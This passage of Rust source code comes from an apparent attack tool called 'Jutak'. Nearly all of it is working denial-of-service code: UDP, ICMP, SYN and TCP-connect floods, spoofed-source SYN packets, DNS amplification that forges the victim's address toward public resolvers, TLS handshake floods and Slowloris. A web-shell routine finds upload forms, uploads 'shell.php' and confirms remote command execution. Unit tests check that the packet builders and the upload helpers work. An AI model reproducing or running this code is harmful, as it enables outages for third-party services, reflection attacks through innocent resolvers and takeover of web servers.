            if best.as_ref().is_none_or(|(closest, _)| distance < *closest) {
                best = Some((distance, value));
            }
        }
        search = pos;
        if search >= window.len() {
            break;
        }
    }
    best.map(|(_, value)| value)
}

fn extract_form_action(body: &str, base: &Url) -> Option<Url> {
    let lower = body.to_ascii_lowercase();
    let mut search = 0usize;
    while let Some(relative) = lower.get(search..)?.find("action=") {
        let idx = search + relative + "action=".len();
        let rest = body.get(idx..)?;
        if let Some(value) = parse_attr_value(rest) {
            let trimmed = value.trim();
            if !trimmed.is_empty()
                && !trimmed.starts_with('#')
                && !trimmed.starts_with("javascript:")
                && !trimmed.starts_with("mailto:")
                && let Ok(joined) = base.join(trimmed)
            {
                return Some(joined);
            }
        }
        search = idx;
        if search >= lower.len() {
            break;
        }
    }
    None
}

/// Pull a path echoed by an upload response (JSON or HTML) back into a URL.
fn find_uploaded_path(body: &str, filename: &str, base: &Url) -> Option<Url> {
    let idx = body.find(filename)?;
    let bytes = body.as_bytes();
    let mut start = idx;
    while start > 0 {
        let byte = bytes[start - 1];
        if matches!(
            byte,
            b'"' | b'\'' | b' ' | b'\t' | b'\n' | b'\r' | b'(' | b'[' | b'{' | b'=' | b':'
        ) {
            break;
        }
        start -= 1;
    }
    let mut end = idx + filename.len();
    while end < bytes.len() {
        let byte = bytes[end];
        if matches!(
            byte,
            b'"' | b'\''
                | b' '
                | b'\t'
                | b'\n'
                | b'\r'
                | b')'
                | b']'
                | b'}'
                | b','
                | b';'
                | b'<'
                | b'>'
                | b'\\'
        ) {
            break;
        }
        end += 1;
    }
    let candidate = body.get(start..end)?.trim().replace("\\/", "/");
    if candidate.is_empty() {
        return None;
    }
    let candidate = if candidate.starts_with("//") {
        format!("https:{candidate}")
    } else {
        candidate
    };
    if candidate.starts_with("http://") || candidate.starts_with("https://") {
        Url::parse(&candidate).ok()
    } else {
        base.join(candidate.trim_start_matches('/')).ok()
    }
}

async fn verify_shell(client: &Client, url: &Url, timeout: Duration) -> bool {
    let mut probe = url.clone();
    probe
        .query_pairs_mut()
        .append_pair("c", "echo JUTAK_SHELL_OK");
    let Ok(resp) = client.get(probe).timeout(timeout).send().await else {
        return false;
    };
    if !resp.status().is_success() {
        return false;
    }
    resp.text()
        .await
        .map(|body| body.contains("JUTAK_SHELL_OK"))
        .unwrap_or(false)
}

fn failed(
    url: &str,
    mode: AttackMode,
    duration: Duration,
    workers: usize,
    notes: Vec<String>,
    error_kind: Option<String>,
) -> AttackRunResponse {
    AttackRunResponse {
        ok: false,
        mode: mode.as_str().to_string(),
        url: url.to_string(),
        target_ip: None,
        target_port: 0,
        duration_ms: duration.as_millis() as u64,
        workers,
        sent: 0,
        bytes_sent: 0,
        bytes_received: 0,
        errors: 0,
        rate_per_sec: 0.0,
        status_counts: BTreeMap::new(),
        findings: Vec::new(),
        shells: Vec::new(),
        notes,
        error: error_kind,
    }
}

async fn resolve_single_ip(url: &Url) -> Option<IpAddr> {
    let host = url.host_str()?.trim();
    let port = url.port_or_known_default().unwrap_or(443);
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Some(ip);
    }
    let resolved = tokio::net::lookup_host((host, port)).await.ok()?;
    let mut fallback = None;
    for addr in resolved {
        if is_public_ip(addr.ip()) {
            return Some(addr.ip());
        }
        fallback.get_or_insert(addr.ip());
    }
    fallback
}

async fn resolve_resolvers(raw: &[String]) -> Vec<SocketAddr> {
    let defaults = [
        "1.1.1.1:53",
        "8.8.8.8:53",
        "9.9.9.9:53",
        "208.67.222.222:53",
    ];
    let items: Vec<String> = if raw.is_empty() {
        defaults.iter().map(|s| s.to_string()).collect()
    } else {
        raw.iter()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .map(|s| {
                if s.contains(':') {
                    s
                } else {
                    format!("{s}:53")
                }
            })
            .collect()
    };

    let mut out = Vec::new();
    for item in items {
        if let Ok(addr) = item.parse::<SocketAddr>() {
            out.push(addr);
            continue;
        }
        if let Ok(mut addrs) = tokio::net::lookup_host(item.as_str()).await
            && let Some(addr) = addrs.find(|a| a.is_ipv4())
        {
            out.push(addr);
        }
    }
    out
}

fn udp_flood(
    target: SocketAddr,
    payload_len: usize,
    random_ports: bool,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = UdpSocket::bind("0.0.0.0:0").map_err(|e| format!("udp socket: {e}"))?;
    let payload = vec![0x4a_u8; payload_len];
    let mut rng = Rng::new(seed);
    let started = Instant::now();
    let mut sent = 0u64;
    while started.elapsed() < duration {
        let port = if random_ports {
            rng.range(1, 65_535) as u16
        } else {
            target.port()
        };
        let dest = SocketAddr::new(target.ip(), port);
        match socket.send_to(&payload, dest) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn icmp_flood(
    target: Ipv4Addr,
    payload_len: usize,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::ICMPV4))
        .map_err(|e| format!("icmp raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    let mut rng = Rng::new(seed ^ 0x1c4d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);
    let mut packet = vec![0u8; 8 + payload_len];
    while started.elapsed() < duration {
        let seq = sent as u16;
        packet[0] = 8; // echo request
        packet[1] = 0;
        packet[2] = 0;
        packet[3] = 0;
        packet[4..6].copy_from_slice(&(rng.next() as u16).to_be_bytes());
        packet[6..8].copy_from_slice(&seq.to_be_bytes());
        for (idx, byte) in packet[8..].iter_mut().enumerate() {
            *byte = (idx as u8).wrapping_mul(31).wrapping_add(seed as u8);
        }
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());

        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn syn_flood(
    target: Ipv4Addr,
    target_port: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::TCP))
        .map_err(|e| format!("syn raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0x5b1d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);

    while started.elapsed() < duration {
        let src = random_public_ipv4(&mut rng);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut tcp = vec![0u8; 20];
        tcp[0..2].copy_from_slice(&src_port.to_be_bytes());
        tcp[2..4].copy_from_slice(&target_port.to_be_bytes());
        tcp[4..8].copy_from_slice(&(rng.next() as u32).to_be_bytes());
        tcp[8..12].copy_from_slice(&0u32.to_be_bytes());
        tcp[12] = 0x50;
        tcp[13] = 0x02; // SYN
        tcp[14..16].copy_from_slice(&64_240u16.to_be_bytes());
        tcp[16..18].copy_from_slice(&0u16.to_be_bytes());
        tcp[18..20].copy_from_slice(&0u16.to_be_bytes());
        let tcp_sum = tcp_checksum(src, target, &tcp);
        tcp[16..18].copy_from_slice(&tcp_sum.to_be_bytes());

        let packet = build_ipv4(src, target, 6, &tcp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
fn dns_amplification(
    target: Ipv4Addr,
    domain: &str,
    resolvers: &[SocketAddr],
    qtype: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    if resolvers.is_empty() {
        return Ok(());
    }
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::UDP))
        .map_err(|e| format!("dns raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0xd45);
    let started = Instant::now();
    let mut sent = 0u64;

    while started.elapsed() < duration {
        let resolver = resolvers[rng.range(0, resolvers.len() as u64 - 1) as usize];
        let IpAddr::V4(dst) = resolver.ip() else {
            continue;
        };
        let query = build_dns_query(domain, qtype, rng.next() as u16);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut udp = vec![0u8; 8];
        udp[0..2].copy_from_slice(&src_port.to_be_bytes());
        udp[2..4].copy_from_slice(&resolver.port().to_be_bytes());
        udp[4..6].copy_from_slice(&((8 + query.len()) as u16).to_be_bytes());
        udp[6..8].copy_from_slice(&0u16.to_be_bytes());
        udp.extend_from_slice(&query);

        let packet = build_ipv4(target, dst, 17, &udp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(resolver)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn build_dns_query(domain: &str, qtype: u16, id: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(64);
    out.extend_from_slice(&id.to_be_bytes());
    out.extend_from_slice(&0x0100u16.to_be_bytes()); // recursion desired
    out.extend_from_slice(&1u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    for label in domain.trim_end_matches('.').split('.') {
        if label.is_empty() {
            continue;
        }
        let bytes = label.as_bytes();
        if bytes.len() > 63 {
            continue;
        }
        out.push(bytes.len() as u8);
        out.extend_from_slice(bytes);
    }
    out.push(0);
    out.extend_from_slice(&qtype.to_be_bytes());
    out.extend_from_slice(&1u16.to_be_bytes());
    out
}

fn build_ipv4(src: Ipv4Addr, dst: Ipv4Addr, protocol: u8, payload: &[u8], id: u16) -> Vec<u8> {
    let total_len = 20 + payload.len();
    let mut header = vec![0u8; 20];
    header[0] = 0x45;
    header[1] = 0;
    header[2..4].copy_from_slice(&(total_len as u16).to_be_bytes());
    header[4..6].copy_from_slice(&id.to_be_bytes());
    header[6..8].copy_from_slice(&0u16.to_be_bytes());
    header[8] = 64;
    header[9] = protocol;
    header[10..12].copy_from_slice(&0u16.to_be_bytes());
    header[12..16].copy_from_slice(&src.octets());
    header[16..20].copy_from_slice(&dst.octets());
    let sum = checksum(&header);
    header[10..12].copy_from_slice(&sum.to_be_bytes());
    header.extend_from_slice(payload);
    header
}

fn tcp_checksum(src: Ipv4Addr, dst: Ipv4Addr, tcp: &[u8]) -> u16 {
    let mut pseudo = Vec::with_capacity(12 + tcp.len());
    pseudo.extend_from_slice(&src.octets());
    pseudo.extend_from_slice(&dst.octets());
    pseudo.push(0);
    pseudo.push(6);
    pseudo.extend_from_slice(&(tcp.len() as u16).to_be_bytes());
    pseudo.extend_from_slice(tcp);
    checksum(&pseudo)
}

fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut idx = 0;
    while idx + 1 < data.len() {
        sum += u16::from_be_bytes([data[idx], data[idx + 1]]) as u32;
        idx += 2;
    }
    if idx < data.len() {
        sum += (data[idx] as u32) << 8;
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

fn pace(started: Instant, sent: u64, rate: u32) {
    if rate == 0 || !sent.is_multiple_of(16) {
        return;
    }
    let target = Duration::from_secs_f64(sent as f64 / rate as f64);
    if let Some(remaining) = target.checked_sub(started.elapsed()) {
        std::thread::sleep(remaining);
    }
}

fn random_public_ipv4(rng: &mut Rng) -> Ipv4Addr {
    loop {
        let a = rng.range(1, 223) as u8;
        let b = rng.range(0, 255) as u8;
        let c = rng.range(0, 255) as u8;
        let d = rng.range(1, 254) as u8;
        let ip = Ipv4Addr::new(a, b, c, d);
        if !(ip.is_private()
            || ip.is_loopback()
            || ip.is_link_local()
            || ip.is_multicast()
            || ip.is_broadcast())
        {
            return ip;
        }
    }
}

struct Rng {
    state: u64,
}

impl Rng {
    fn new(seed: u64) -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0x9e37_79b9_7f4a_7c15);
        Self {
            state: (seed ^ nanos).max(1),
        }
    }

    fn next(&mut self) -> u64 {
        let mut x = self.state;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.state = x;
        x.wrapping_mul(0x2545_f491_4f6c_dd1d)
    }

    /// Inclusive range.
    fn range(&mut self, lo: u64, hi: u64) -> u64 {
        if hi <= lo {
            return lo;
        }
        lo + self.next() % (hi - lo + 1)
    }
}

/// Build a rustls client config once and share it between Slowloris and the
/// TLS handshake flood. Both aws-lc-rs and ring are compiled in through the
/// dependency tree, so rustls cannot pick a process-wide default on its own.
fn tls_client_config() -> Result<Arc<tokio_rustls::rustls::ClientConfig>, String> {
    let mut roots = tokio_rustls::rustls::RootCertStore::empty();
    roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
    let provider = tokio_rustls::rustls::crypto::aws_lc_rs::default_provider();
    let config = tokio_rustls::rustls::ClientConfig::builder_with_provider(Arc::new(provider))
        .with_safe_default_protocol_versions()
        .map_err(|e| format!("tls config: {e}"))?
        .with_root_certificates(roots)
        .with_no_client_auth();
    Ok(Arc::new(config))
}

#[allow(clippy::too_many_arguments)]
async fn tcp_connect_flood(
    ip: IpAddr,
    port: u16,
    workers: usize,
    rate: u32,
    timeout: Duration,
    duration: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let deadline = Instant::now() + duration;
    let workers = workers.clamp(1, MAX_WORKERS);
    let per_worker_rate = if rate == 0 {
        0.0
    } else {
        rate as f64 / workers as f64
    };
    let mut handles = Vec::with_capacity(workers);
    for worker in 0..workers {
        let m = metrics.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            let mut seq = worker as u64 * 1_000_003;
            while Instant::now() < deadline {
                seq = seq.wrapping_add(1);
                match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(mut stream)) => {
                        let request = format!(
                            "GET /?_jutak={seq} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: JutakConnect/1.0\r\nAccept: */*\r\nConnection: close\r\n\r\n"
                        );
                        if stream.write_all(request.as_bytes()).await.is_ok() {
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.bytes_sent
                                .fetch_add(request.len() as u64, Ordering::Relaxed);
                        } else {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                        // Drop the stream immediately to churn the accept queue.
                    }
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                    }
                }
                if per_worker_rate > 0.0 {
                    tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                }
            }
        }));
    }
    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn tls_flood(
    host: &str,
    ip: IpAddr,
    port: u16,
    workers: usize,
    rate: u32,
    timeout: Duration,
    duration: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let config = tls_client_config()?;
    let host = host.to_string();
    let deadline = Instant::now() + duration;
    let workers = workers.clamp(1, MAX_WORKERS);
    let per_worker_rate = if rate == 0 {
        0.0
    } else {
        rate as f64 / workers as f64
    };
    let mut handles = Vec::with_capacity(workers);
    for _ in 0..workers {
        let config = config.clone();
        let host = host.clone();
        let m = metrics.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            while Instant::now() < deadline {
                let server_name =
                    match tokio_rustls::rustls::pki_types::ServerName::try_from(host.clone()) {
                        Ok(name) => name,
                        Err(_) => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                            break;
                        }
                    };
                let tcp = match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(stream)) => stream,
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                        if per_worker_rate > 0.0 {
                            tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate))
                                .await;
                        }
                        continue;
                    }
                };
                let connector = tokio_rustls::TlsConnector::from(config.clone());
                match tokio::time::timeout(timeout, connector.connect(server_name, tcp)).await {
                    Ok(Ok(mut stream)) => {
                        let request = b"GET / HTTP/1.1\r\nConnection: close\r\n\r\n";
                        let _ = stream.write_all(request).await;
                        m.sent.fetch_add(1, Ordering::Relaxed);
                        m.bytes_sent
                            .fetch_add(request.len() as u64, Ordering::Relaxed);
                    }
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                    }
                }
                if per_worker_rate > 0.0 {
                    tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                }
            }
        }));
    }
    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn slowloris(
    host: &str,
    ip: IpAddr,
    port: u16,
    tls: bool,
    path: &str,
    connections: usize,
    duration: Duration,
    timeout: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let tls_config = if tls {
        Some(tls_client_config()?)
    } else {
        None
    };
    let host = host.to_string();
    let path = path.to_string();
    let deadline = Instant::now() + duration;
    let mut handles = Vec::with_capacity(connections);

    for _ in 0..connections {
        let m = metrics.clone();
        let host = host.clone();
        let path = path.clone();
        let tls_config = tls_config.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            let mut retry_delay = Duration::from_millis(500);
            while Instant::now() < deadline {
                let stream = match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(stream)) => stream,
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                        tokio::time::sleep(retry_delay.min(Duration::from_secs(2))).await;
                        retry_delay = (retry_delay * 2).min(Duration::from_secs(4));
                        continue;
                    }
                };
                retry_delay = Duration::from_millis(500);
                m.sent.fetch_add(1, Ordering::Relaxed);

                if let Some(config) = tls_config.clone() {
                    let server_name =
                        match tokio_rustls::rustls::pki_types::ServerName::try_from(host.clone()) {
                            Ok(name) => name,
                            Err(_) => {
                                m.errors.fetch_add(1, Ordering::Relaxed);
                                continue;
                            }
                        };
                    let connector = tokio_rustls::TlsConnector::from(config);
                    match tokio::time::timeout(timeout, connector.connect(server_name, stream))
                        .await
                    {
                        Ok(Ok(stream)) => {
                            run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                        }
                        _ => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                } else {
                    run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                }
            }
        }));
    }

    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

async fn run_slowloris_stream<S>(
    mut stream: S,
    host: &str,
    path: &str,
    deadline: Instant,
    metrics: Arc<Metrics>,
) where
    S: tokio::io::AsyncWrite + Unpin,
{
    let request = format!(
        "GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: JutakSlowloris/1.0\r\nAccept: */*\r\n"
    );
    let mut sent_headers = 0u64;
    if stream.write_all(request.as_bytes()).await.is_ok() {
        let _ = stream.flush().await;
        metrics
            .bytes_sent
            .fetch_add(request.len() as u64, Ordering::Relaxed);
    } else {
        metrics.errors.fetch_add(1, Ordering::Relaxed);
        return;
    }

    // Never send the final CRLF: the request stays half-open and keeps a
    // worker busy until the server or our duration gives up.
    while Instant::now() < deadline {
        let remaining = deadline.saturating_duration_since(Instant::now());
        tokio::time::sleep(remaining.min(Duration::from_millis(SLOWLORIS_KEEPALIVE_MS))).await;
        if Instant::now() >= deadline {
            break;
        }
        sent_headers = sent_headers.wrapping_add(1);
        let line = format!("X-Jutak-Keepalive: {sent_headers}\r\n");
        if tokio::time::timeout(Duration::from_secs(5), async {
            stream.write_all(line.as_bytes()).await?;
            stream.flush().await
        })
        .await
        .is_ok()
        {
            metrics
                .bytes_sent
                .fetch_add(line.len() as u64, Ordering::Relaxed);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn checksum_matches_known_icmp_echo_request() {
        // Header + "abcd" payload computed with the standard internet checksum.
        let mut packet = vec![8u8, 0, 0, 0, 0x12, 0x34, 0, 1];
        packet.extend_from_slice(b"abcd");
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());
        assert_eq!(checksum(&packet), 0);
    }

    #[test]
    fn dns_query_encodes_labels_and_qtype() {
        let query = build_dns_query("example.com", 255, 0x1234);
        assert_eq!(&query[0..2], &[0x12, 0x34]);
        assert_eq!(&query[2..4], &[0x01, 0x00]);
        assert!(query.windows(8).any(|w| w == b"\x07example"));
        assert_eq!(&query[query.len() - 4..], &[0, 0xff, 0, 1]);
    }

    #[test]
    fn ipv4_header_has_valid_checksum() {
        let packet = build_ipv4(
            Ipv4Addr::new(10, 0, 0, 1),
            Ipv4Addr::new(10, 0, 0, 2),
            6,
            &[0u8; 20],
            7,
        );
        assert_eq!(checksum(&packet[..20]), 0);
        assert_eq!(packet[0], 0x45);
        assert_eq!(packet[9], 6);
    }

    #[test]
    fn rng_range_is_inclusive_and_bounded() {
        let mut rng = Rng::new(42);
        for _ in 0..1_000 {
            let value = rng.range(10, 20);
            assert!((10..=20).contains(&value));
        }
    }

    #[test]
    fn mode_serialization_matches_frontend_contract() {
        let raw = serde_json::to_string(&AttackMode::HttpGetFlood).unwrap();
        assert_eq!(raw, "\"http_get_flood\"");
        let parsed: AttackMode = serde_json::from_str("\"dns_amplification\"").unwrap();
        assert_eq!(parsed, AttackMode::DnsAmplification);
    }

    #[test]
    fn new_modes_serialize() {
        assert_eq!(
            serde_json::to_string(&AttackMode::TcpConnectFlood).unwrap(),
            "\"tcp_connect_flood\""
        );
        assert_eq!(
            serde_json::to_string(&AttackMode::TlsFlood).unwrap(),
            "\"tls_flood\""
        );
        assert_eq!(
            serde_json::to_string(&AttackMode::ShellHunt).unwrap(),
            "\"shell_hunt\""
        );
    }

    #[test]
    fn multipart_body_wraps_file_field() {
        let body = multipart_file_body(
            "upload",
            "shell.php",
            b"<?php ?>",
            "application/octet-stream",
        );
        let text = String::from_utf8(body).unwrap();
        assert!(text.contains("name=\"upload\"; filename=\"shell.php\""));
        assert!(text.contains(MULTIPART_BOUNDARY));
        assert!(text.contains("<?php ?>"));
    }

    #[test]
    fn file_input_name_is_extracted_from_tag() {
        let html = r#"<form action="/handle.php" method="post"><input name="userfile" type="file"></form>"#;
        assert_eq!(extract_file_input_name(html).as_deref(), Some("userfile"));
    }

    #[test]
    fn form_action_is_resolved_against_base() {
        let base = Url::parse("https://example.com/dir/page").unwrap();
        let html = r#"<form action="/upload.php" method="post"></form>"#;
        let action = extract_form_action(html, &base).unwrap();
        assert_eq!(action.as_str(), "https://example.com/upload.php");
    }

    #[test]
    fn uploaded_path_is_found_in_json() {
        let base = Url::parse("https://example.com/").unwrap();
        let body = r#"{"url":"\/uploads\/2026\/jutak_shell.php","ok":true}"#;
        let found = find_uploaded_path(body, "jutak_shell.php", &base).unwrap();
        assert_eq!(
            found.as_str(),
            "https://example.com/uploads/2026/jutak_shell.php"
        );
    }

    #[test]
    fn uploaded_path_handles_absolute_url() {
        let base = Url::parse("https://example.com/").unwrap();
        let body = r#"<a href="https://cdn.example.net/x/jutak_shell.php">ok</a>"#;
        let found = find_uploaded_path(body, "jutak_shell.php", &base).unwrap();
        assert_eq!(found.as_str(), "https://cdn.example.net/x/jutak_shell.php");
    }
}
